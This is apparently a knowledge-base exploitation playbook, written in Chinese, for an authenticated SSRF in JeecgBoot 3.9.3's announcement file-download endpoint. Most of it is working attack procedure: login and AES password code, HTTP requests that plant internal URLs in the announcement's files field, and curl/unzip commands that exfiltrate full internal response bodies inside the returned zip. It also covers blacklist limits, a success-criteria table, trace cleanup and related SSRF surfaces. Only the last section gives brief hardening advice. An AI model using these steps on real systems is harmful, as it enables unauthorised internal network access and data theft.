# JeecgBoot 3.9.3 `/sys/annountCement/downLoadFiles` 公告 files 服务端请求（全正文写回 zip）

## 0. 一句话

公告行的 `files` 字段由服务端逐条真实 GET，HTTP 200 的响应正文被**逐字节写成返回 zip 的同名条目**。
黑名单只挡 127.0.0.1/链路本地，RFC1918 全放行 ⇒ 持一枚 `sys_user` token 即可把内网任意 HTTP 接口的**完整响应体**原样带出。
接口本体无 `@RequiresPermissions`（仅需登录 + Shiro JwtFilter），零凭据调用回 401/93B「token为空!」。

## 1. 前置条件

- 目标 JeecgBoot 3.x / Pro，API 前缀 `/jeecgboot`（从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取）。
- **一枚有效 `sys_user` 会话的 `X-Access-Token`**（任意低权账号即可，本接口只看登录态）。
- 写入端（`POST /sys/annountCement/add`）需 `system:sysAnnouncement:add`；无写权限时**借用任一 `files` 非空的既有公告行 id**，直接跳到第 4 步。
- 必须直连：`curl -sk --noproxy '*'` / `requests(trust_env=False, verify=False)`；走本地 mitm 代理会造出假 200 或改变出口。
- 出站目标须是 RFC1918（127.0.0.1 / 169.254 / localhost 被拦），且返回 **HTTP 200** 才会写正文。
- 请求间隔 ≥2.9s（该部署对高频敏感）。

## 2. 取会话（JeecgBoot 两段式登录）

```http
GET /jeecgboot/sys/getEncryptedString HTTP/1.1
Host: <target>
-->
200 {"code":0,"result":{"key":"<16B key>","iv":"<16B iv>"}}      # 出厂硬编码；本部署 mLogin 亦接受明文口令

POST /jeecgboot/sys/mLogin HTTP/1.1
Host: <target>
Content-Type: application/json

{"username":"<user>","password":"<plain or base64(AES-CBC-PKCS7(pw,key,iv))>"}
-->
200 {"code":200,"result":{"token":"<X-Access-Token>"}}
```

```python
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
enc = lambda pw, k, iv: base64.b64encode(AES.new(k.encode(), AES.MODE_CBC, iv.encode()).encrypt(pad(pw.encode(), 16))).decode()
```

## 3. 写入端：把内网 URL 塞进公告行 files

`files` 是**逗号分隔**的 URL 串，服务端原样存储、不做 URL 校验。

```http
POST /jeecgboot/sys/annountCement/add HTTP/1.1
Host: <target>
X-Access-Token: <token>
Content-Type: application/json

{"titile":"qa-ssrf-probe","msgContent":"qa",
 "files":"http://<internal-ip>:8080/jeecg-boot/sys/getEncryptedString,http://<internal-ip>:8080/jeecg-boot/actuator/httpexchanges?size=5"}
-->
200 {"code":200,"message":"添加成功！","success":true}
```

`add` 不回 id，紧接着取最新一行：

```http
GET /jeecgboot/sys/annountCement/list?pageNo=1&pageSize=15&column=createTime&order=desc HTTP/1.1
X-Access-Token: <token>
-->
200 result.records[0] = {"id":"<announcement-id>","titile":"qa-ssrf-probe","files":"http://<internal-ip>:8080/..."}
```

> 用 `titile`/`msgContent` 打标记，取回时按标记认行，别拿 records[0] 盲猜（并发写入会错行）。

## 4. 执行端：下载 zip，条目里就是响应正文

```http
GET /jeecgboot/sys/annountCement/downLoadFiles?id=<announcement-id> HTTP/1.1
X-Access-Token: <token>
-->
200 Content-Type: application/zip   （Content-Disposition: attachment）
```

解包：

```bash
curl -sk --noproxy '*' -H "X-Access-Token: $TOK" \
  "https://<target>/jeecgboot/sys/annountCement/downLoadFiles?id=$ID" -o r.zip
unzip -o r.zip -d out/ && wc -c out/*
# 条目命名规则：<URL 最后一段 basename>_<序号>.   例：getEncryptedString_1.
```

实测（3.9.3）：zip 714B，`getEncryptedString_1.` = 124B，内容
`{"code":0,"result":{"iv":"...","key":"..."},"timestamp":<下载时刻>}`，
与目标内网接口实时返回一致（timestamp 为下载时刻，可作"实时请求"的铁证）；
同包 4 个 actuator 条目 **0 字节**。

## 5. 判据表

| 现象 | 含义 |
|---|---|
| zip 条目正文与内网接口实时响应逐字节一致 | 全正文回读成立（本条目主结论） |
| zip 条目 0 字节 | 目标可达但非 200 / 不可达 / 非 HTTP（建连被拒、超时、4xx/5xx 均不写正文） |
| zip 内容截断 / 500 且无 zip | 目标命中黑名单（127.0.0.1、::1、169.254、localhost）导致打包时抛 runtime |
| 404 / 0B | 公告 id 不存在（阴性对照，可先用 `id=999999999999999999` 验证） |
| 401 / 93B「token为空!」 | 没带 X-Access-Token 或头名写错（真载体是 `X-Access-Token` 或 `?token=`） |
| 401 / 111B「Token失效，请重新登录!」 | token 过期/被踢；ShiroRealm 只认 Redis token，离线伪造 HS256 无效 |

注意：**不能设置自定义请求头**，所以打需要 Header 鉴权的内网接口时，只能挑支持 query 参数鉴权或匿名可达的叶；
路径/查询串原样出站，可用来打 `/actuator/*`、`/jmreport/*`、内网其他实例的 `sys/getEncryptedString` 等。

## 6. 常见失败原因

1. 前缀写成 `/jeecg-boot` → 200/126B「路径不存在」。本部署真实前缀 `/jeecgboot`。
2. `add` 成功但 `downLoadFiles` 回 404/0B → id 取错（并发写入），或该部署公告数据走多租户/部门过滤，换自己刚建的 id 重试。
3. 内网全 0 字节 → 先确认目标端口是否真 HTTP 200：用同产品的 `/sys/common/uploadImgByHttp` 做状态码 oracle 交叉验证（见 kb:jeecgboot-3.9.3-sys-common-uploadimgbyhttp-fileurl-ssrf-stat），它能报 `响应码: N`。
4. 文件名被 zip 化 → 条目名带序号后缀，别按原 URL 全路径找；`unzip -l` 先看清单。
5. 清理不彻底留痕 → 用 `DELETE /sys/annountCement/deleteBatch?ids=<id>` 删自建行。

## 7. 与同产品其它 SSRF 面的分工

- **本接口**：需 token，固定路径，**全正文回读**，可读 JSON/HTML/文本，不可自定义头；不能打二进制以外的特殊协议（只走 http(s)）。
- `/sys/common/uploadImgByHttp`：需 token，仅回状态码/异常，无正文（kb:50244）→ 做端口/状态码 oracle。
- `/openapi/call/{path}` 签名代调：需三表授权，可任意路径且回显正文（更高档，kb:27978）→ 拿不到授权行时的替代就是本接口。
- 零凭据路径已实测 401（kb:43533 负面情报）——**本面必须先有会话**，两者不矛盾，别据此判死。

## 8. 加固视角

① `files` 只允许受控 OSS/白名单域名，解析后校验最终 IP 在公网段并逐跳校验重定向；
② 禁止把响应正文落进对外交付物（打包下载改服务端转存 + 签名 URL，不回传内容）；
③ `downLoadFiles` 补 `@RequiresPermissions("system:sysAnnouncement:download")` 并在打包前做权限/属主校验。